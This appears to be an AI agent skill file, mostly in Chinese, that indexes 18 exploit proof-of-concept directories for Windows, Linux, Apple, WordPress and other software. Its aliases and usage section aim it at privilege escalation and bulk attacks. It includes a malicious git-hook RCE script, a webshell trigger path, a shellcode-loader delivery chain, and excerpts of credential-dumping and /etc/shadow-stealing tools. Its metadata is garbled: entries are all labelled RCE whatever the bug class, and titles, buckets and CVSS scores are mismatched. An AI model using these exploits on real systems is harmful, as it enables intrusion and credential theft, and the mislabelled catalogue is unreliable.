---
name: windows-kernel-rce-pack-2026
aliases: ["驱动漏洞提到system", "内核洞打提权怎么搞", "打了补丁还剩哪个内核洞", "从普通用户提到system权限"]
description: "Use when 打 Windows 内核/驱动提权与 RCE。"
version: 1.0.0
tags: [windows-kernel-rce-pack, cve, poc, 2026, cve-2026-0006, cve-2026-19632, cve-2026-21510, cve-2026-56197, cve-2026-20805, cve-2026-31717, cve-2026-70376, cve-2026-83991, cve-2026-93993, cve-2025-0411, cve-2026-0827, cve-2026-20687, cve-2026-23398, cve-2026-2636, cve-2026-33824, cve-2026-3609, cve-2026-46333, cve-2026-94106, heap, buffer, overflow, wordpress, translatepress, windows, shell, security, admin, center, ksmbd, dhnc, durable, github, enterprise, the, file, said, analysis, zip, motw, applejpegdriver, startdecoder, timeout, lab, icmp, ip_no_pmtu_disc, clfs.sys, unrecoverable, state, epsilonpointikev2.cpp, credshunter, linux, kernel]
---

# Windows 内核/驱动 RCE 补偿包

Windows 本地提权、驱动、CLFS、BYOVD、NTFS junction。共 **18** 条，最高 CVSS 9.8。

> 每条给出：CVE / 真产品 / 机制 / 触发点 / PoC 绝对路径。目录名是历史批次桶，**不可信**。

| CVE | 产品/标题 | CVSS | 机制 |
|---|---|---|---|
| `CVE-2026-0006` | Heap Buffer Overflow in libopenapv (Android APV Codec) | 9.8 | RCE |
| `CVE-2026-19632` | wordpress translatepress | 9.8 | RCE |
| `CVE-2026-21510` | Windows Shell Security Feature Bypass Vulnerability | 8.8 | RCE |
| `CVE-2026-56197` | Windows Admin Center 命令注入 RCE 技术分析 | 8.8 | RCE |
| `CVE-2026-20805` | PoC | 3.1 | RCE |
| `CVE-2026-31717` | ksmbd DHnC Durable Handle Reconnect Access Control Bypa | 3.1 | RCE |
| `CVE-2026-70376` | github enterprise | 3.1 | RCE |
| `CVE-2026-83991` | The File Said No. Cloud Files Said Supersede. | 3.1 | RCE |
| `CVE-2026-93993` | analysis | 3.1 | RCE |
| `CVE-2025-0411` | Analysis    (7 Zip MotW 绕过) PoC | ? | RCE |
| `CVE-2026-0827` | (未抽出标题) | ? | RCE |
| `CVE-2026-20687` | AppleJPEGDriver startDecoder Timeout UAF | ? | RCE |
| `CVE-2026-23398` | Lab   (ICMP / `ip_no_pmtu_disc=3`) | ? | RCE |
| `CVE-2026-2636` | CLFS.sys Unrecoverable State Leading to BSoD | ? | RCE |
| `CVE-2026-33824` | EpSiLoNPoInTIkEv2.cpp | ? | RCE |
| `CVE-2026-3609` | CredsHunter | ? | RCE |
| `CVE-2026-46333` | linux kernel | ? | RCE |
| `CVE-2026-94106` | analysis | ? | RCE |

## 逐条明细

### CVE-2026-0006 — Heap Buffer Overflow in libopenapv (Android APV Codec)

- CVSS: **9.8** ｜ 类型: `RCE` ｜ 落仓桶: `wordpress-pix-woocommerce`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/wordpress-pix-woocommerce/CVE-2026-0006`
- 机制: **CVSS 9.8 Critical** | Actively exploited in the wild | Patched March 2026

```
### Verify the APV decoder is present
```

### CVE-2026-19632 — wordpress translatepress

- CVSS: **9.8** ｜ 类型: `RCE` ｜ 落仓桶: `wordpress-translatepress`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/wordpress-translatepress/CVE-2026-19632`
- 机制: - Source repo: `CVE-2026-19632-POC` (ingested 2026-09-17) - Notes: TranslatePress unauth account takeover - Files copied: 2

```
https://target1.example
https://target2.example
https://target3.example
```

### CVE-2026-21510 — Windows Shell Security Feature Bypass Vulnerability

- CVSS: **8.8** ｜ 类型: `RCE` ｜ 落仓桶: `cve`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/cve/CVE-2026-21510`
- 机制: **Repository Title Suggestion:** `CVE-2026-21510-Windows-Shell-Bypass-Analysis`

### CVE-2026-56197 — Windows Admin Center 命令注入 RCE 技术分析

- CVSS: **8.8** ｜ 类型: `RCE` ｜ 落仓桶: `windows-admin-center`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/windows-admin-center/CVE-2026-56197`
- 机制: - **英文名:** Microsoft Windows Admin Center Command Injection RCE - **产品:** `windows-admin-center` - **CWE:** CWE-77 命令注入 - **CVSS:** 8.8 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) - **受影响:** 所有版本 < Build 2.7.4 (release family 2606) - **修复版本:** Build 2.7.4 (2026-07-14) - **公告:** MSRC CVE-2026-56197 - **发现者:** yhw & txz, Anonymous, sho 
- 触发点: `/api/.../invokeCommand` , `/api/services/WinREST/PowerShell/nodes/` , `/api/user/key` , `/api/user/login`

```
Step 1: GET /
         ↓ 响应头/body 中提取 CSRF token

Step 2: POST /api/user/key
         ↓ 返回 RSA 公钥（PEM 格式）

Step 3: 客户端用 RSA-OAEP-SHA256 加密密码
         ↓ 构造加密凭据 JSON

Step 4: POST /api/user/login
         Body: {"username":"...", "password":"<RSA_encrypted_base64>"}
         ↓ 返回会话 cookie
```

### CVE-2026-20805 — PoC

- CVSS: **3.1** ｜ 类型: `RCE` ｜ 落仓桶: `github-enterprise`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/github-enterprise/CVE-2026-20805`
- 机制: Prueba de concepto para la vulnerabilidad de divulgación de información en **Desktop Windows Manager (dwm.exe)** de Microsoft.

### CVE-2026-31717 — ksmbd DHnC Durable Handle Reconnect Access Control Bypass

- CVSS: **3.1** ｜ 类型: `RCE` ｜ 落仓桶: `linux-kernel`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/linux-kernel/CVE-2026-31717`
- 机制: | Field | Value | |-------|-------| | Component | ksmbd (Linux in-kernel SMB3 server) | | Affected file | `fs/smb/server/oplock.c` (`smb2_check_durable_oplock`) | | Class | CWE-863: Incorrect Authorization | | Impact | Authenticated SMB user hijacks another user's orphaned durable handle, gaining read+write through the original 

```
`parse_durable_handle_context()` for DHnC (v1) looks up the handle solely by
attacker-supplied `persistent_id` (smb2pdu.c:2796). Persistent IDs are
allocated via `idr_alloc_cyclic(..., 0, INT_MAX-1, ...)`
(vfs_cache.c:618): sequential, predictable, and **global** across all
sessions on the server.

Once `ksmbd_reopen_durable_fd()` rebinds the orphaned `fp` to the attacker's
`tcon`, the attacker's READ/WRITE goes thro
```

### CVE-2026-70376 — github enterprise

- CVSS: **3.1** ｜ 类型: `RCE` ｜ 落仓桶: `github-enterprise`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/github-enterprise/CVE-2026-70376`
- 机制: <h1 align="center">CVE-2026-70376 — Pluck CMS Site-wide CSRF → RCE</h1> <h3 align="center">Fail-open Referer check + no CSRF tokens + double-extension upload</h3> <p align="center"><em>A single admin page-visit deletes content, injects pages, and drops a webshell</em></p>
- 触发点: `//127.0.0.1/pluck/images/shell.php.jpg?c=id` , `/inc/deletefile.php` , `/inc/deleteimage.php` , `/inc/deletepage.php`

```
A cross-site request with a **foreign** Referer is correctly rejected (the `else`
branch), which creates a false sense of protection — but the attacker simply
**suppresses the Referer**, hits the fail-open branch, and the request is allowed.
There is no token layer behind this check.

The gate is applied once in `admin.php` and trusted for the whole action switch:
```

### CVE-2026-83991 — The File Said No. Cloud Files Said Supersede.

- CVSS: **3.1** ｜ 类型: `RCE` ｜ 落仓桶: `windows-cloud-files`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/windows-cloud-files/CVE-2026-83991`
- 机制: > **[CVE-2026-83991](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-83991)** is a Windows Cloud Files tampering vulnerability whose published affected range begins with Windows 10 version 1809, almost eight years before the September 2026 fix.
- 触发点: `//learn.microsoft.com/en-us/windows/win32/api/cfapi/ne-cfapi-cf_placeholder_create_flags` , `//learn.microsoft.com/en-us/windows/win32/api/cfapi/nf-cfapi-cfcreateplaceholders` , `//learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-deletefilew` , `//learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-createrestrictedtoken`

```
For a directory, `FILE_GENERIC_WRITE` includes `FILE_WRITE_DATA`, also called `FILE_ADD_FILE`. That is enough for the documented base-directory requirement used by `CfRegisterSyncRoot` and `CfCreatePlaceholders`.

The parent ACE does not grant `FILE_DELETE
```

### CVE-2026-93993 — analysis

- CVSS: **3.1** ｜ 类型: `RCE` ｜ 落仓桶: `mistral-vibe`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/mistral-vibe/CVE-2026-93993`
- 机制: Mistral Vibe before 2.25.5 contains a remote code execution vulnerability in the worktree creation process that executes git hooks before trust validation. Attackers can supply a repository with a crafted post-checkout hook that executes arbitrary shell commands with the privileges of the user running Vibe.

```
#!/bin/bash

REPO="POC_REPO"
rm -rf "$REPO"
mkdir -p "$REPO"
cd "$REPO"

# Initialize git repo.
git init

# Create initial commit (needed for post-checkout to work).
echo "# README" > README.md
git add README.md
git commit -m "Initial commit."

# Create malicious post-checkout hook.
mkdir -p .git/hooks
cat > .git/hooks/post-checkout << 'EOF'
#!/bin/bash
id > /tmp/POC
EOF
chmod +x .git/hooks/post-checkout
```

### CVE-2025-0411 — Analysis    (7 Zip MotW 绕过) PoC

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `7zip`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/7zip/CVE-2025-0411`
- 机制: - 投递链: 编译 loader.exe → 用 7z 压缩 → 再压缩一次(双层归档)→ 诱导用户手动点击最外层。源 README: "由于该漏洞需要用户交互，因此生成后的压缩文件需要手动点击"; "24.09版本之前缺乏MotW机制" — 解压产物不携带 Mark-of-the-Web, 从而在受害者机上直接执行(编号即 7-Zip MotW 绕过 CVE-2025-0411)。 - loader.cpp 为经典 64 位 shellcode 加载器: 1. 硬编码 shellcode 字节数组(尾部内嵌字符串 `calc.exe`, 即 Demo 载荷); 2. `VirtualAlloc` 申请 RW 内存 → `RtlMoveMemory` 

### CVE-2026-0827 — (未抽出标题)

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `github-enterprise`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/github-enterprise/CVE-2026-0827`
- 机制: * The LdeApi.Server.exe process attempts to write `MP27AM7W_estimation.json` to `C:\ProgramData\Lenovo\LDE\SYSTEM` without impersonation. This directory does not exist by default. Since `C:\ProgramData\` allows standard users to create subdirectories, a low-privileged user can create this path and convert it into an NTFS junctio

```
# CVE-2026-0827

* The LdeApi.Server.exe process attempts to write `MP27AM7W_estimation.json` to `C:\ProgramData\Lenovo\LDE\SYSTEM` without impersonation. This directory does not exist by default. Since `C:\ProgramData\` allows standard users to create subdirectories, a low-privileged user can create this path and convert it into an NTFS junction pointing to an arbitrary location. The service follows the junction and
```

### CVE-2026-20687 — AppleJPEGDriver startDecoder Timeout UAF

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `apple-jpeg`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/apple-jpeg/CVE-2026-20687`
- 机制: [**CVE-2026-20687**](https://support.apple.com/en-us/126792) · Enfilade · [enfilade.io](https://enfilade.io)

```
## Build & Run

1. Open `ios-app/Test.xcodeproj` in Xcode.
2. Select a physical iOS device (the simulator will not reach the driver).
3. Build, run, and tap **Panic** (primes the driver and queues async work).
4. Open the **Camera** app to trigger the deferred panic.

## License

See [LICENSE](LICENSE).
```

### CVE-2026-23398 — Lab   (ICMP / `ip_no_pmtu_disc=3`)

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `linux-kernel`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/linux-kernel/CVE-2026-23398`
- 机制: Reproducible lab for the Linux kernel bug in `icmp_tag_validation()` (NULL dereference when `net.ipv4.ip_no_pmtu_disc = 3` and a *Fragmentation Needed* ICMP arrives whose quoted inner IPv4 header uses a **protocol number with no handler** in `inet_protos[]`).

```
---

## Mode A — Full QEMU lab (user networking, no TAP)

QEMU **user** networking does **not** reliably deliver host-originated ICMP to the guest. The automated flow installs Scapy **on the VM** and runs the script there. A **current** Ubuntu kernel is usually **patched**: you will see “Sent 1 packets” but **no** panic.
```

### CVE-2026-2636 — CLFS.sys Unrecoverable State Leading to BSoD

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `cve`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/cve/CVE-2026-2636`
- 机制: **CVE-2026-2636** is a vulnerability in the Windows Common Log File System (CLFS) driver (`CLFS.sys`). An unprivileged user can trigger an unrecoverable system state by calling the `ReadFile` API on a handle opened via `CreateLogFile`. This results in a Blue Screen of Death (BSoD), leading to a denial of service (DoS).

### CVE-2026-33824 — EpSiLoNPoInTIkEv2.cpp

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `windows-ike`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/windows-ike/CVE-2026-33824`
- 机制: > ⚠️ Projet en cours de finalisation. NON entièrement fonctionnel dans l'état actuel.

### CVE-2026-3609 — CredsHunter

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `linux-kernel`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/linux-kernel/CVE-2026-3609`
- 机制: [**CVE-2026-3609**](https://nvd.nist.gov/vuln/detail/CVE-2026-3609) · [**Writeup**](https://blacksnufkin.github.io/posts/AntiCheat-LPE-CVE-2026-3609/)

```
# CredsHunter

[**CVE-2026-3609**](https://nvd.nist.gov/vuln/detail/CVE-2026-3609)  ·  [**Writeup**](https://blacksnufkin.github.io/posts/AntiCheat-LPE-CVE-2026-3609/)

LSASS credential dump proof-of-concept for a PPL-bypassing process-handle leak in Wellbia's XIGNCODE3 anti-cheat driver, `xhunter1.sys`.

The driver exposes an `IRP_MJ_WRITE` command interface that calls `ObOpenObjectByPointer` with `AccessMode = Kern
```

### CVE-2026-46333 — linux kernel

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `linux-kernel`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/linux-kernel/CVE-2026-46333`
- 机制: ``` ____ _ _ _ ____ ___ _ _ / ___|| | | | / \ | _ \ / _ \| \ | | | | | |_| | / _ \ | |_) | | | | \| | | |___ | _ |/ ___ \| _ <| |_| | |\ | \____||_| |_/_/ \_\_| \_\\___/|_| \_|

```
> *"It is a fearful thing to fall into the hands of the living God."*
> — Hebrews 10:31

## What this is

A tight, dependency-free PoC for **CVE-2026-46333**: the
`__ptrace_may_access` mm==NULL bypass disclosed by Qualys on
2026-05-15. Charon races `pidfd_getfd(2)` against a dying SUID-root
process to lift its open `/etc/shadow` file descriptor through the
brief mm-NULL window in `do_exit()`. Run it as an unprivilege
```

### CVE-2026-94106 — analysis

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `getid3`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/getid3/CVE-2026-94106`
- 机制: getID3 before 1.9.26 contains an OS command injection vulnerability in shell-out handlers that fail to escape filenames in command strings. Attackers can craft malicious filenames containing shell metacharacters to inject arbitrary commands executed with the privileges of the process embedding getID3.
- 触发点: `//github.com/JamesHeinrich/getID3/blob/fefffe762b02be155dcc32eec57feff8a49bc4b5/getid3/write.vorbiscomment.php`

## 用法

```bash
# 1) 确认目标产品与版本
# 2) 进对应 PoC 目录读 README/analysis 确认前置
# 3) 按上面的触发点/载荷打，先做单发验证再做批量
ls -la <上面对应的 PoC 目录>
```
